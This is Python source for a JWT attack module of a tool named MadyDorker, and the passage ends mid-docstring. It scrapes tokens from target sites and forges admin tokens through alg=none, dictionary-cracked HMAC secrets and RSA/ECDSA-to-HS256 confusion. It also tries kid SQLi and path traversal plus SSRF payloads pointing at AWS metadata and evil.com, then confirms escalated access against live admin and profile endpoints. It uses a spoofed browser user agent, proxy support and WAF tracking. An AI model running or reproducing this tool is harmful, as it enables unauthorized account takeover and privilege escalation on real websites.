"""
MadyDorker v7.6 — JWT (JSON Web Token) Attack Scanner v2.0

v2.0 upgrades:
  ▸ Forged-token auto-verification: forge token → send to auth endpoint → check response
  ▸ Admin-escalation test: change role/sub claim → verify elevated access
  ▸ New fields: severity, admin_escalated
  ▸ Severity classification: critical/high/medium/low on every finding

v1.0 features:
- Algorithm confusion (RS256 → HS256)
- None algorithm bypass
- Weak HMAC secrets (dictionary attack)
- Key ID (kid) injection (SQLi, path traversal)
- JWK/JWKS spoofing
- Token expiry bypass
- Claim manipulation
- ECDSA key confusion
- jti replay detection
"""

import asyncio
import aiohttp
import base64
import hashlib
import hmac
import json
import logging
import re
import struct
import time
from dataclasses import dataclass, field
from typing import List, Optional, Dict, Tuple
from urllib.parse import urlparse

logger = logging.getLogger("madydorker.jwt")


@dataclass
class JWTResult:
    url: str
    vulnerable: bool = False
    technique: str = ""
    original_token: str = ""
    forged_token: str = ""
    confidence: float = 0.0
    details: str = ""
    severity: str = "high"
    admin_escalated: bool = False
    forged_verified: bool = False


def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()


def _b64url_decode(s: str) -> bytes:
    s += '=' * (4 - len(s) % 4)
    return base64.urlsafe_b64decode(s)


def _decode_jwt(token: str) -> Optional[Tuple[dict, dict, str]]:
    """Decode JWT into (header, payload, signature_b64)."""
    parts = token.split('.')
    if len(parts) != 3:
        return None
    try:
        header = json.loads(_b64url_decode(parts[0]))
        payload = json.loads(_b64url_decode(parts[1]))
        return header, payload, parts[2]
    except Exception:
        return None


def _forge_jwt_none(payload: dict) -> str:
    """Create JWT with alg=none (no signature)."""
    header = {"alg": "none", "typ": "JWT"}
    h = _b64url_encode(json.dumps(header, separators=(',', ':')).encode())
    p = _b64url_encode(json.dumps(payload, separators=(',', ':')).encode())
    return f"{h}.{p}."


def _forge_jwt_hs256(payload: dict, secret, header_extra: dict = None) -> str:
    """Create JWT signed with HS256 and given secret (str or bytes)."""
    header = {"alg": "HS256", "typ": "JWT"}
    if header_extra:
        header.update(header_extra)
    h = _b64url_encode(json.dumps(header, separators=(',', ':')).encode())
    p = _b64url_encode(json.dumps(payload, separators=(',', ':')).encode())
    signing_input = f"{h}.{p}".encode()
    key_bytes = secret if isinstance(secret, bytes) else secret.encode()
    sig = hmac.new(key_bytes, signing_input, hashlib.sha256).digest()
    s = _b64url_encode(sig)
    return f"{h}.{p}.{s}"


# Common weak JWT secrets for dictionary attack
WEAK_SECRETS = [
    "secret", "password", "123456", "jwt_secret", "changeme",
    "test", "key", "admin", "s3cr3t", "supersecret",
    "jwt", "token", "access", "private", "public",
    "1234567890", "abcdefg", "mykey", "hmac", "auth",
    "HS256", "default", "example", "demo", "dev",
    "", "\x00", " ", "null", "undefined",
    "JWT_SECRET", "SECRET_KEY", "APP_SECRET", "API_KEY",
    "your-256-bit-secret", "AllYourBase", "keyboard cat",
    "shhhhh", "my_secret", "super_secret", "mysecretkey",
    "secretkey", "qwerty", "letmein", "welcome",
]

# JWT-like pattern
JWT_PATTERN = re.compile(r'eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}')


class JWTScanner:
    """JWT vulnerability scanner."""

    def __init__(self, timeout: int = 15, max_concurrent: int = 10,
                 user_agent: str = None, proxy: str = None):
        self.timeout = timeout
        self.semaphore = asyncio.Semaphore(max_concurrent)
        self.user_agent = user_agent or (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36"
        )
        self.proxy = proxy

    async def scan(self, url: str, session: aiohttp.ClientSession,
                   token: str = None, waf_name: str = None) -> List[JWTResult]:
        """Run JWT attack suite.
        
        If token is not provided, attempts to extract one from the page.
        """
        self._waf_name = waf_name  # v7.8: WAF-aware routing (stored for logging)
        results = []

        # Step 1: Find JWT tokens
        tokens = []
        if token:
            tokens.append(token)
        else:
            tokens = await self._extract_tokens(url, session)

        if not tokens:
            return results

        for jwt_token in tokens[:3]:  # Test max 3 tokens
            decoded = _decode_jwt(jwt_token)
            if not decoded:
                continue
            
            header, payload, sig = decoded
            
            # Test 1: None algorithm bypass
            none_result = await self._test_none_alg(url, session, jwt_token, payload)
            if none_result:
                results.append(none_result)

            # Test 2: Weak secret (HS256 dictionary attack)
            weak_result = self._test_weak_secret(jwt_token, header, payload)
            if weak_result:
                results.append(weak_result)

            # Test 3: Algorithm confusion (RS256 → HS256)
            if header.get("alg", "").startswith("RS"):
                confusion_result = await self._test_alg_confusion(
                    url, session, jwt_token, header, payload
                )
                if confusion_result:
                    results.append(confusion_result)

            # Test 4: kid injection
            if "kid" in header:
                kid_result = await self._test_kid_injection(
                    url, session, jwt_token, header, payload
                )
                if kid_result:
                    results.append(kid_result)

            # Test 4b: kid SSRF (remote URL in kid)
            if "kid" in header:
                kid_ssrf = await self._test_kid_ssrf(
                    url, session, jwt_token, header, payload
                )
                if kid_ssrf:
                    results.append(kid_ssrf)

            # Test 5: Expired token still accepted
            exp_result = await self._test_expired_token(url, session, jwt_token, payload)
            if exp_result:
                results.append(exp_result)

            # Test 6: jku/x5u header spoofing
            jku_result = await self._test_jku_x5u_spoofing(
                url, session, jwt_token, header, payload
            )
            if jku_result:
                results.append(jku_result)

            # Test 7: JWK header injection
            jwk_result = await self._test_jwk_header_injection(
                url, session, jwt_token, payload
            )
            if jwk_result:
                results.append(jwk_result)

            # Test 8: Sub/iss claim tampering
            claim_result = await self._test_claim_tampering(
                url, session, jwt_token, header, payload
            )
            if claim_result:
                results.append(claim_result)

            # Test 9: ECDSA key confusion (ES256→HS256)
            if header.get("alg", "").startswith("ES"):
                ecdsa_result = await self._test_ecdsa_confusion(
                    url, session, jwt_token, header, payload
                )
                if ecdsa_result:
                    results.append(ecdsa_result)

            # Test 10: jti replay detection
            if "jti" in payload:
                replay_result = await self._test_jti_replay(
                    url, session, jwt_token
                )
                if replay_result:
                    results.append(replay_result)

            # ── v2.0: Classify severity on every finding ──
            for r in results:
                self.classify_severity(r)

            # ── v2.0: Forged-token auto-verification ──
            # For each result with a forged token, verify it's actually accepted
            cracked_secret = None
            for r in results:
                if r.forged_token and not r.forged_verified:
                    try:
                        # Reconstruct the full forged token (results truncate it)
                        # Re-forge based on technique
                        if "weak secret" in r.technique.lower():
                            # Extract secret from details
                            import re as _re
                            sec_match = _re.search(r"secret cracked: '([^']*)'", r.details)
                            if sec_match:
                                cracked_secret = sec_match.group(1)
                                admin_p = payload.copy()
                                admin_p["exp"] = int(time.time()) + 3600
                                admin_p["role"] = "admin"
                                full_forged = _forge_jwt_hs256(admin_p, cracked_secret)
                            else:
                                continue
                        elif "none" in r.technique.lower():
                            admin_p = payload.copy()
                            admin_p["exp"] = int(time.time()) + 3600
                            admin_p["role"] = "admin"
                            full_forged = _forge_jwt_none(admin_p)
                        else:
                            continue

                        verified, evidence = await self.verify_forged_token(
                            url, session, jwt_token, full_forged,
                        )
                        if verified:
                            r.forged_verified = True
                            r.severity = "critical"
                            r.details += f" | VERIFIED: {evidence}"
                            logger.warning(f"[JWT] Forged token verified @ {url[:60]}")
                    except Exception as e:
                        logger.debug(f"JWT verify error: {e}")

            # ── v2.0: Admin escalation test ──
            if results:
                try:
                    admin_result = await self.test_admin_escalation(
                        url, session, jwt_token, header, payload,
                        cracked_secret=cracked_secret,
                    )
                    if admin_result:
                        results.insert(0, admin_result)
                        logger.warning(f"[JWT] Admin escalation confirmed @ {url[:60]}")
                except Exception as e:
                    logger.debug(f"JWT admin escalation error: {e}")

        return results

    async def _extract_tokens(self, url: str, session: aiohttp.ClientSession) -> List[str]:
        """Extract JWT tokens from page response (headers, body, cookies)."""
        tokens = []
        try:
            async with self.semaphore:
                async with session.get(
                    url, ssl=False, allow_redirects=True, proxy=self.proxy,
                    timeout=aiohttp.ClientTimeout(total=self.timeout)
                ) as resp:
                    body = await resp.text(errors="ignore")
                    
                    # Check response headers
                    for hname, hval in resp.headers.items():
                        for match in JWT_PATTERN.finditer(hval):
                            tokens.append(match.group())
                    
                    # Check cookies
                    for cookie in resp.cookies.values():
                        for match in JWT_PATTERN.finditer(str(cookie.value)):
                            tokens.append(match.group())
                    
                    # Check body
                    for match in JWT_PATTERN.finditer(body):
                        tokens.append(match.group())

        except Exception as e:
            logger.debug(f"JWT token extraction error: {e}")

        # Deduplicate
        return list(dict.fromkeys(tokens))[:10]

    async def _test_none_alg(self, url: str, session: aiohttp.ClientSession,
                              original_token: str, payload: dict) -> Optional[JWTResult]:
        """Test if server accepts alg=none (unsigned token)."""
        # Modify payload to be admin
        forged_payload = payload.copy()
        forged_payload["exp"] = int(time.time()) + 3600
        if "role" in forged_payload:
            forged_payload["role"] = "admin"
        if "admin" in forged_payload:
            forged_payload["admin"] = True

        # Try multiple none variants
        for alg_val in ["none", "None", "NONE", "nOnE"]:
            header = {"alg": alg_val, "typ": "JWT"}
            h = _b64url_encode(json.dumps(header, separators=(',', ':')).encode())
            p = _b64url_encode(json.dumps(forged_payload, separators=(',', ':')).encode())
            forged = f"{h}.{p}."

            # Get baseline with original token
            base_status, base_len = await self._send_with_token(url, session, original_token)
            # Send forged token
            forge_status, forge_len = await self._send_with_token(url, session, forged)

            if base_status and forge_status:
                # If forged token gets authenticated response
                if forge_status < 400:
                    # Must also check the response is meaningfully similar (not a generic error page)
                    len_ratio = forge_len / max(base_len, 1)
                    if base_status >= 400 or (0.5 < len_ratio < 2.0 and forge_len > 50):
                        return JWTResult(
                            url=url,
                            vulnerable=True,
                            technique=f"JWT none algorithm bypass (alg={alg_val})",
                            original_token=original_token[:50] + "...",
                            forged_token=forged[:50] + "...",
                            confidence=0.85,
                            details="Server accepts unsigned JWT tokens",
                        )

        return None

    def _test_weak_secret(self, token: str, header: dict, payload: dict) -> Optional[JWTResult]:
        """Test if JWT uses a weak HMAC secret (offline dictionary attack)."""
        if header.get("alg") not in ("HS256", "HS384", "HS512"):
            return None

        parts = token.split('.')
        signing_input = f"{parts[0]}.{parts[1]}".encode()
        sig_bytes = _b64url_decode(parts[2])

        alg = header["alg"]
        hash_func = {
            "HS256": hashlib.sha256,
            "HS384": hashlib.sha384,
            "HS512": hashlib.sha512,
        }[alg]

        for secret in WEAK_SECRETS:
            computed = hmac.new(secret.encode(), signing_input, hash_func).digest()
            if hmac.compare_digest(computed, sig_bytes):
                # Found the secret — forge a new token
                forged_payload = payload.copy()
                forged_payload["exp"] = int(time.time()) + 86400
                if "role" in forged_payload:
                    forged_payload["role"] = "admin"
                
                forged = _forge_jwt_hs256(forged_payload, secret)
                return JWTResult(
                    url="",
                    vulnerable=True,
                    technique=f"JWT weak secret ({alg})",
                    original_token=token[:50] + "...",
                    forged_token=forged[:50] + "...",
                    confidence=0.99,
                    details=f"JWT secret cracked: '{secret}'",
                )

        return None

    async def _test_alg_confusion(self, url: str, session: aiohttp.ClientSession,
                                   original_token: str, header: dict,
                                   payload: dict) -> Optional[JWTResult]:
        """Test RS256→HS256 algorithm confusion.
        
        Fetches the JWKS public key and attempts to sign with HS256
        using the public key material as the HMAC secret.
        """
        # Delegate to the full RSA→HS256 forge test
        return await self._test_rsa_hs256_forge(url, session, original_token, header, payload)

    async def _test_kid_injection(self, url: str, session: aiohttp.ClientSession,
                                   original_token: str, header: dict,
                                   payload: dict) -> Optional[JWTResult]:
        """Test kid (Key ID) header injection — SQLi or path traversal."""
        kid_payloads = [
            # SQLi in kid
            ("' UNION SELECT 'secret' -- ", "secret", "kid_sqli"),
            # Path traversal to known file
            ("../../dev/null", "", "kid_path_null"),
            ("../../../dev/null", "", "kid_path_null2"),
            # Use /dev/null as key (empty key)
            ("/dev/null", "", "kid_devnull"),
        ]

        for kid_val, signing_key, technique in kid_payloads:
            forged_payload = payload.copy()
            forged_payload["exp"] = int(time.time()) + 3600

            forged = _forge_jwt_hs256(
                forged_payload, signing_key,
                header_extra={"kid": kid_val}
            )

            base_status, base_len = await self._send_with_token(url, session, original_token)
            forge_status, forge_len = await self._send_with_token(url, session, forged)

            if forge_status and forge_status < 400:
                return JWTResult(
                    url=url,
                    vulnerable=True,
                    technique=f"JWT kid injection ({technique})",
                    original_token=original_token[:50] + "...",
                    forged_token=forged[:50] + "...",
                    confidence=0.80,
                    details=f"kid={kid_val}",
                )

        return None

    async def _test_expired_token(self, url: str, session: aiohttp.ClientSession,
                                   original_token: str, payload: dict) -> Optional[JWTResult]:
        """Test if server accepts expired tokens (exp not validated)."""
        if "exp" not in payload:
            return None

        now = int(time.time())
        # If token is already expired, test it directly
        if payload["exp"] <= now:
            status, _ = await self._send_with_token(url, session, original_token)
            if status and status < 400:
                return JWTResult(
                    url=url, vulnerable=True,
                    technique="JWT expired token accepted",
                    original_token=original_token[:50] + "...",
                    confidence=0.70,
                    details=f"Token expired at {payload['exp']} but still accepted (now={now})",
                )
            return None

        # Token not expired yet — forge one with past exp using weak secret or none-alg
        forged_payload = payload.copy()
        forged_payload["exp"] = now - 86400  # Expired 24h ago

        # Try alg=none with expired exp
        forged_none = _forge_jwt_none(forged_payload)
        status, _ = await self._send_with_token(url, session, forged_none)
        if status and status < 400:
            return JWTResult(
                url=url, vulnerable=True,
                technique="JWT expired token + none alg accepted",
                original_token=original_token[:50] + "...",
                forged_token=forged_none[:50] + "...",
                confidence=0.85,
                details=f"Forged token with exp={forged_payload['exp']} (past) accepted",
            )

        return None

    async def _test_kid_ssrf(
        self, url: str, session: aiohttp.ClientSession,
        original_token: str, header: dict, payload: dict,
    ) -> Optional[JWTResult]:
        """Test kid SSRF — some libraries fetch the key from a remote URL in kid."""
        parsed = urlparse(url)
        kid_ssrf_payloads = [
            (f"http://127.0.0.1:1/{_b64url_encode(b'test')}", "secret", "kid_ssrf_localhost"),
            (f"http://169.254.169.254/latest/meta-data/", "secret", "kid_ssrf_aws"),
            (f"https://{parsed.netloc}@evil.com/key", "secret", "kid_ssrf_at_bypass"),
            (f"http://[::1]/key", "secret", "kid_ssrf_ipv6"),
        ]

        base_status, base_len = await self._send_with_token(url, session, original_token)
        if not base_status:
            return None

        for kid_val, signing_key, technique in kid_ssrf_payloads:
            forged_payload = payload.copy()
            forged_payload["exp"] = int(time.time()) + 3600
            forged = _forge_jwt_hs256(
                forged_payload, signing_key,
                header_extra={"kid": kid_val}
            )
            forge_status, forge_len = await self._send_with_token(url, session, forged)

            if not forge_status:
                continue

            # Server tries to fetch from URL → different error than normal auth failure
            if forge_status >= 500 and base_status < 500:
                return JWTResult(
                    url=url, vulnerable=True,
                    technique=f"JWT kid SSRF ({technique})",
                    original_token=original_token[:50] + "...",
                    forged_token=forged[:50] + "...",
                    confidence=0.70,
                    details=f"kid={kid_val} caused server error {forge_status} (SSRF likely)",
                )
            # Or token accepted
            if forge_status < 400:
                return JWTResult(
                    url=url, vulnerable=True,
                    technique=f"JWT kid SSRF ({technique})",
                    original_token=original_token[:50] + "...",
                    forged_token=forged[:50] + "...",
                    confidence=0.85,
                    details=f"kid={kid_val} — forged token accepted",
                )
        return None

    async def _test_ecdsa_confusion(
        self, url: str, session: aiohttp.ClientSession,
        original_token: str, header: dict, payload: dict,
    ) -> Optional[JWTResult]:
        """Test ECDSA key confusion (ES256→HS256).

        Similar to RS256→HS256 but uses the EC public key as HMAC secret.
        CVE-2022-23529 and similar affect node-jose, PyJWT, etc.
        """
        pubkey_data = await self._fetch_public_key_pem(url, session)
        if not pubkey_data:
            return None

        # Try to extract EC key components for HMAC signing
        key_variants = [pubkey_data]
        try:
            jwk = json.loads(pubkey_data)
            # EC keys have x and y coordinates
            x_val = jwk.get("x", "")
            y_val = jwk.get("y", "")
            if x_val:
                key_variants.append(_b64url_decode(x_val).decode("latin-1"))
            if x_val and y_val:
                # Concatenated x||y as key material
                xy = _b64url_decode(x_val) + _b64url_decode(y_val)
                key_variants.append(xy.decode("latin-1"))
        except Exception:
            pass

        forged_payload = payload.copy()
        forged_payload["exp"] = int(time.time()) + 3600
        if "role" in forged_payload:
            forged_payload["role"] = "admin"

        base_status, _ = await self._send_with_token(url, session, original_token)

        for key_material in key_variants:
            try:
                forged = _forge_jwt_hs256(forged_payload, key_material)
                forge_status, _ = await self._send_with_token(url, session, forged)
                if forge_status and forge_status < 400:
                    return JWTResult(
                        url=url, vulnerable=True,
                        technique="JWT ECDSA→HS256 algorithm confusion",
                        original_token=original_token[:50] + "...",
                        forged_token=forged[:50] + "...",
                        confidence=0.95,
                        details="Forged HS256 token with EC public key accepted!",
                    )
            except Exception as e:
                logger.debug(f"ECDSA confusion attempt failed: {e}")

        return None

    async def _test_jti_replay(
        self, url: str, session: aiohttp.ClientSession,
        original_token: str,
    ) -> Optional[JWTResult]:
        """Test if jti (JWT ID) is enforced for replay prevention.

        Sends the same token twice in quick succession. If both succeed,
        jti is not validated (replay is possible).
        """
        s1, l1 = await self._send_with_token(url, session, original_token)
        if not s1 or s1 >= 400:
            return None

        # Small delay then replay
        await asyncio.sleep(0.5)
        s2, l2 = await self._send_with_token(url, session, original_token)

        if s2 and s2 < 400:
            return JWTResult(
                url=url, vulnerable=True,
                technique="JWT jti replay — token reuse accepted",
                original_token=original_token[:50] + "...",
                confidence=0.60,
                details="Same JWT accepted twice — jti not enforced for replay prevention",
            )
        return None

    async def _send_with_token(self, url: str, session: aiohttp.ClientSession,
                                token: str, cookie_name: str = None) -> Tuple[Optional[int], int]:
        """Send request with JWT token in Authorization header (or cookie). Returns (status, body_len)."""
        headers = {
            "User-Agent": self.user_agent,
        }
        cookies = None
        if cookie_name:
            cookies = {cookie_name: token}
        else:
            headers["Authorization"] = f"Bearer {token}"
        try:
            async with self.semaphore:
                async with session.get(
                    url, headers=headers, cookies=cookies, ssl=False,
                    allow_redirects=True, proxy=self.proxy,
                    timeout=aiohttp.ClientTimeout(total=self.timeout)
                ) as resp:
                    body = await resp.text(errors="ignore")
                    return resp.status, len(body)
        except Exception:
            return None, 0

    # ═══════════════════════════════════════════════════════════════
    #   v5.0 ENHANCED: JWK HEADER INJECTION
    # ═══════════════════════════════════════════════════════════════

    async def _test_jwk_header_injection(
        self, url: str, session: aiohttp.ClientSession,
        original_token: str, payload: dict,
    ) -> Optional[JWTResult]:
        """Test JWK header injection — embed attacker's key directly in JWT header.
        
        If the server trusts the 'jwk' claim in the JWT header to verify
        the signature, an attacker can embed their own key and self-sign.
        """
        # Generate a known HS256 key and embed it as a JWK in the header
        attacker_secret = "madydork_jwk_test_key_12345"
        # Simplified JWK for HS256 (oct type)
        jwk_key = {
            "kty": "oct",
            "k": _b64url_encode(attacker_secret.encode()),
            "alg": "HS256",
        }

        forged_payload = payload.copy()
        forged_payload["exp"] = int(time.time()) + 3600
        if "role" in forged_payload:
            forged_payload["role"] = "admin"

        forged = _forge_jwt_hs256(
            forged_payload, attacker_secret,
            header_extra={"jwk": jwk_key}
        )

        base_status, base_len = await self._send_with_token(url, session, original_token)
        forge_status, forge_len = await self._send_with_token(url, session, forged)

        if forge_status and forge_status < 400:
            return JWTResult(
                url=url, vulnerable=True,
                technique="JWT jwk header injection",
                original_token=original_token[:50] + "...",
                forged_token=forged[:50] + "...",
                confidence=0.90,
                details="Server trusts embedded JWK in token header — self-signed token accepted",
            )
        return None

    # ═══════════════════════════════════════════════════════════════
    #   v5.0 ENHANCED: SUB/ISS CLAIM TAMPERING
    # ═══════════════════════════════════════════════════════════════

    async def _test_claim_tampering(
        self, url: str, session: aiohttp.ClientSession,
        original_token: str, header: dict, payload: dict,
    ) -> Optional[JWTResult]:
        """Test if modifying claims (sub, role, iss) is accepted.
        
        Uses alg=none since if the server doesn't validate the signature,
        claim changes can escalate privileges.
        """
        base_status, base_len = await self._send_with_token(url, session, original_token)
        if not base_status:
            return None

        tamperings = []
        if "sub" in payload:
            t = payload.copy()
            t["sub"] = "admin"
            t["exp"] = int(time.time()) + 3600
            tamperings.append(("sub→admin", t))
        if "role" in payload:
            t = payload.copy()
            t["role"] = "admin"
            t["exp"] = int(time.time()) + 3600
            tamperings.append(("role→admin", t))
        if "is_admin" in payload or "admin" in payload:
            t = payload.copy()
            t["is_admin"] = True
            t["admin"] = True
            t["exp"] = int(time.time()) + 3600
            tamperings.append(("admin=true", t))
        # Always try adding admin claim even if not present
        if not tamperings:
            t = payload.copy()
            t["role"] = "admin"
            t["admin"] = True
            t["exp"] = int(time.time()) + 3600
            tamperings.append(("inject admin claims", t))

        for desc, tampered_payload in tamperings:
            forged = _forge_jwt_none(tampered_payload)
            forge_status, forge_len = await self._send_with_token(url, session, forged)
            if forge_status and forge_status < 400:
                return JWTResult(
                    url=url, vulnerable=True,
                    technique=f"JWT claim tampering ({desc})",
                    original_token=original_token[:50] + "...",
                    forged_token=forged[:50] + "...",
                    confidence=0.80,
                    details=f"Tampered claims accepted: {desc}",
                )
        return None

    # ═══════════════════════════════════════════════════════════════
    #   v5.0 ENHANCED: jku/x5u HEADER SPOOFING
    # ═══════════════════════════════════════════════════════════════

    async def _test_jku_x5u_spoofing(
        self, url: str, session: aiohttp.ClientSession,
        original_token: str, header: dict, payload: dict,
    ) -> Optional[JWTResult]:
        """Test jku (JWK Set URL) and x5u (X.509 URL) header injection.
        
        If the server fetches keys from the URL in jku/x5u headers without
        validation, we can point it to our own JWKS and forge tokens.
        """
        parsed = urlparse(url)
        
        # Payloads that try to override key source URLs
        spoofing_headers = [
            # jku — tell server to fetch keys from a URL we control
            {"jku": f"http://localhost:1337/.well-known/jwks.json"},
            {"jku": f"http://127.0.0.1/.well-known/jwks.json"},
            {"jku": f"https://{parsed.netloc}@evil.com/jwks.json"},
            {"jku": f"https://{parsed.netloc}/.well-known/jwks.json#@evil.com"},
            # x5u — tell server to fetch X.509 cert from URL
            {"x5u": f"http://localhost:1337/cert.pem"},
            {"x5u": f"http://127.0.0.1/cert.pem"},
        ]

        base_status, base_len = await self._send_with_token(url, session, original_token)
        if not base_status:
            return None

        for spoof_hdr in spoofing_headers:
            try:
                # Forge a token with the spoofed header
                forged_payload = payload.copy()
                forged_payload["exp"] = int(time.time()) + 3600
                if "role" in forged_payload:
                    forged_payload["role"] = "admin"
                if "admin" in forged_payload:
                    forged_payload["admin"] = True

                # We sign with HS256/empty key — if server trusts our spoofed jku,
                # it would try to fetch from our URL (which we don't control here,
                # but a status change reveals the injection)
                forged = _forge_jwt_hs256(
                    forged_payload, "secret",
                    header_extra=spoof_hdr,
                )

                forge_status, forge_len = await self._send_with_token(url, session, forged)

                if not forge_status:
                    continue

                # Detection heuristics:
                # 1. Server tries to connect to our spoofed URL → may timeout/error differently
                # 2. Server accepts the token (unlikely without real key, but worth checking)
                spoof_key = list(spoof_hdr.keys())[0]
                spoof_val = list(spoof_hdr.values())[0]

                if forge_status < 400:
                    return JWTResult(
                        url=url,
                        vulnerable=True,
                        technique=f"JWT {spoof_key} spoofing accepted",
                        original_token=original_token[:50] + "...",
                        forged_token=forged[:50] + "...",
                        confidence=0.80,
                        details=f"{spoof_key}={spoof_val}",
                    )

                # If forged token causes a different error than normal auth failure,
                # it may indicate the server tried to fetch the spoofed URL
                if (base_status >= 400 and forge_status >= 500 and
                        forge_status != base_status):
                    return JWTResult(
                        url=url,
                        vulnerable=True,
                        technique=f"JWT {spoof_key} SSRF (server fetches URL)",
                        original_token=original_token[:50] + "...",
                        forged_token=forged[:50] + "...",
                        confidence=0.65,
                        details=f"{spoof_key}={spoof_val} caused status {forge_status}",
                    )

            except Exception as e:
                logger.debug(f"jku/x5u spoofing error: {e}")

        return None

    # ═══════════════════════════════════════════════════════════════
    #   v5.0 ENHANCED: ACTUAL RSA→HS256 FORGE WITH PUBLIC KEY
    # ═══════════════════════════════════════════════════════════════

    async def _fetch_public_key_pem(
        self, url: str, session: aiohttp.ClientSession
    ) -> Optional[str]:
        """Attempt to fetch the RSA public key from JWKS endpoints."""
        parsed = urlparse(url)
        jwks_paths = [
            "/.well-known/jwks.json",
            "/jwks.json",
            "/.well-known/openid-configuration",
            "/oauth/discovery/keys",
            "/api/.well-known/jwks.json",
            "/.well-known/jwt-configuration",
        ]

        for path in jwks_paths:
            jwks_url = f"{parsed.scheme}://{parsed.netloc}{path}"
            try:
                async with self.semaphore:
                    async with session.get(
                        jwks_url, ssl=False, proxy=self.proxy,
                        timeout=aiohttp.ClientTimeout(total=5),
                    ) as resp:
                        if resp.status != 200:
                            continue
                        body = await resp.text(errors="ignore")

                # Handle OpenID discovery (returns JSON with jwks_uri)
                if "openid-configuration" in path:
                    try:
                        discovery = json.loads(body)
                        jwks_uri = discovery.get("jwks_uri")
                        if jwks_uri:
                            async with self.semaphore:
                                async with session.get(
                                    jwks_uri, ssl=False, proxy=self.proxy,
                                    timeout=aiohttp.ClientTimeout(total=5),
                                ) as resp2:
                                    if resp2.status == 200:
                                        body = await resp2.text(errors="ignore")
                    except Exception as _exc:
                        logger.debug(f"Suppressed Exception: {_exc}")
                        continue

                data = json.loads(body)
                keys = data.get("keys", [])
                for key in keys:
                    if key.get("kty") == "RSA":
                        # Convert JWK to PEM format (simplified — n and e)
                        n_b64 = key.get("n", "")
                        e_b64 = key.get("e", "")
                        if n_b64 and e_b64:
                            # Return raw JWK components for HS256 signing
                            # The "public key" for alg confusion is the raw key bytes
                            return json.dumps(key)
            except Exception as _exc:
                logger.debug(f"Suppressed Exception: {_exc}")
                continue

        return None

    async def _test_rsa_hs256_forge(
        self, url: str, session: aiohttp.ClientSession,
        original_token: str, header: dict, payload: dict,
    ) -> Optional[JWTResult]:
        """Actual RSA→HS256 algorithm confusion attack.
        
        Fetches the public RSA key from JWKS, then signs a new token
        using HS256 with the public key bytes as the HMAC secret.
        If the server naively uses the same key for verification
        regardless of algorithm, it will accept our forged token.
        """
        pubkey_data = await self._fetch_public_key_pem(url, session)
        if not pubkey_data:
            return None

        # The attack: sign with HS256 using the public key material as secret
        # Different servers may use different representations of the key
        key_variants = [
            pubkey_data,                         # Raw JWK JSON string
            pubkey_data.encode().decode("unicode_escape"),  # Unescaped
        ]

        # Try to extract just the 'n' value as bytes (some implementations use this)
        try:
            jwk = json.loads(pubkey_data)
            n_val = jwk.get("n", "")
            if n_val:
                n_bytes = _b64url_decode(n_val)
                key_variants.append(n_bytes.decode("latin-1"))
        except Exception as _exc:
            logger.debug(f"Suppressed Exception: {_exc}")
            pass

        forged_payload = payload.copy()
        forged_payload["exp"] = int(time.time()) + 3600
        if "role" in forged_payload:
            forged_payload["role"] = "admin"

        base_status, base_len = await self._send_with_token(url, session, original_token)

        for key_material in key_variants:
            try:
                forged = _forge_jwt_hs256(forged_payload, key_material)
                forge_status, forge_len = await self._send_with_token(
                    url, session, forged
                )

                if forge_status and forge_status < 400:
                    return JWTResult(
                        url=url,
                        vulnerable=True,
                        technique="JWT RSA→HS256 algorithm confusion",
                        original_token=original_token[:50] + "...",
                        forged_token=forged[:50] + "...",
                        confidence=0.95,
                        details="Forged HS256 token with RSA public key accepted!",
                    )
            except Exception as e:
                logger.debug(f"RSA→HS256 forge attempt failed: {e}")

        return None

    # ═══════════════════════════════════════════════════════════════
    #   v2.0: FORGED-TOKEN AUTO-VERIFICATION
    # ═══════════════════════════════════════════════════════════════
    #  After any successful forge, send the forged token to multiple
    #  authenticated endpoints and verify the server actually accepts it
    #  by comparing status codes and response bodies to the original.

    _AUTH_TEST_PATHS = [
        "/api/me", "/api/user", "/api/profile", "/api/account",
        "/api/v1/me", "/api/v1/user", "/api/v1/profile",
        "/user", "/profile", "/account", "/dashboard",
        "/api/admin", "/admin", "/api/v1/admin",
    ]

    async def verify_forged_token(
        self, url: str, session: aiohttp.ClientSession,
        original_token: str, forged_token: str,
    ) -> Tuple[bool, str]:
        """Verify a forged token is actually accepted by auth endpoints.

        Sends both original and forged tokens to common auth endpoints.
        If the forged token gets the same or better access, it's confirmed.

        Returns:
            (verified: bool, evidence: str)
        """
        parsed = urlparse(url)
        base = f"{parsed.scheme}://{parsed.netloc}"

        # Test against the original URL first
        test_urls = [url]
        for path in self._AUTH_TEST_PATHS:
            test_urls.append(f"{base}{path}")

        for test_url in test_urls[:8]:
            try:
                # Send original token
                orig_status, orig_len = await self._send_with_token(
                    test_url, session, original_token
                )
                if not orig_status:
                    continue

                # Send forged token
                forge_status, forge_len = await self._send_with_token(
                    test_url, session, forged_token
                )
                if not forge_status:
                    continue

                # Case 1: Both succeed (forged works just as well)
                if orig_status < 400 and forge_status < 400:
                    return True, (
                        f"Forged token accepted at {test_url}: "
                        f"original={orig_status}({orig_len}B), "
                        f"forged={forge_status}({forge_len}B)"
                    )

                # Case 2: Original fails but forged succeeds (escalation!)
                if orig_status >= 400 and forge_status < 400:
                    return True, (
                        f"Forged token ESCALATED access at {test_url}: "
                        f"original={orig_status}, forged={forge_status}"
                    )

                # Case 3: Both fail but forged gets different error (partial signal)
                if (orig_status >= 400 and forge_status >= 400 and
                        forge_status != orig_status):
                    # Different error code means server processed the forged token differently
                    pass  # Not definitive, continue checking

            except Exception as e:
                logger.debug(f"JWT verify error for {test_url}: {e}")

        return False, ""

    # ═══════════════════════════════════════════════════════════════
    #   v2.0: ADMIN ESCALATION TEST
    # ═══════════════════════════════════════════════════════════════
    #  Forge a token with admin claims and verify it grants elevated
    #  access by checking admin-specific endpoints and response content.

    _ADMIN_INDICATORS = re.compile(
        r'(admin.?panel|manage.?users|admin.?settings|system.?config|'
        r'delete.?user|user.?management|admin.?area|superadmin|'
        r'role.*admin|"role"\s*:\s*"admin"|"is_admin"\s*:\s*true)',
        re.I,
    )

    async def test_admin_escalation(
        self, url: str, session: aiohttp.ClientSession,
        original_token: str, header: dict, payload: dict,
        cracked_secret: str = None,
    ) -> Optional[JWTResult]:
        """Forge a token with admin claims and verify escalated access.

        If a weak secret was cracked or alg=none works, forge admin claims
        (role=admin, sub=admin, is_admin=true) and check if the server
